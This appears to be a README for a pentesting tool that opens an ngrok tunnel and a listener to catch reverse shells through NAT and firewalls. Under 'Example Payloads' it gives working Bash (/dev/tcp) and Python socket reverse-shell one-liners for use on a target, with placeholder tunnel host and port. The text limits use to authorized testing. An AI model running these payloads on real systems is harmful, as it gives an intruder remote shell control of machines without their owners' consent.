# Ngrok Reverse Shell

This Python script creates a reverse shell connection using ngrok as a tunnel, allowing you to bypass NAT and firewall restrictions during penetration testing.

## Features

- Automatic ngrok tunnel creation
- Reverse shell listener
- Interactive shell session
- Multiple payload generation
- Clean resource management

## Prerequisites

- Python 3.x
- Ngrok (https://ngrok.com/download)
- An ngrok account (free registration required)

## Setup

1. Install ngrok:
   - Download from https://ngrok.com/download
   - Extract and place the binary in your PATH
   - Authenticate with your account: `ngrok config add-authtoken YOUR_AUTH_TOKEN`

2. Install required Python packages:
   ```bash
   pip install requests
   ```

## Usage

1. Run the script:
   ```bash
   python ngrok_reverse_shell.py 4444
   ```

2. The script will:
   - Start an ngrok tunnel on the specified port
   - Wait for a connection
   - Print the public URL of the tunnel
   - Generate payloads you can use on the target

3. On the target system, execute one of the generated payloads to establish the connection.

## Example Payloads

Once the script is running, it will generate payloads like these:

**Bash:**
```bash
bash -i >& /dev/tcp/TUNNEL_HOST/TUNNEL_PORT 0>&1
```

**Python:**
```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("TUNNEL_HOST",TUNNEL_PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

## Security Notes

- This tool is intended for authorized penetration testing and educational purposes only
- Only use on systems you own or have explicit permission to test
- Be aware of legal implications in your jurisdiction
- Secure your ngrok account and API tokens

## Troubleshooting

- If ngrok fails to start, ensure it's correctly installed and in your PATH
- Check that the specified port is available
- Verify internet connectivity for ngrok tunneling
- Make sure ngrok is properly authenticated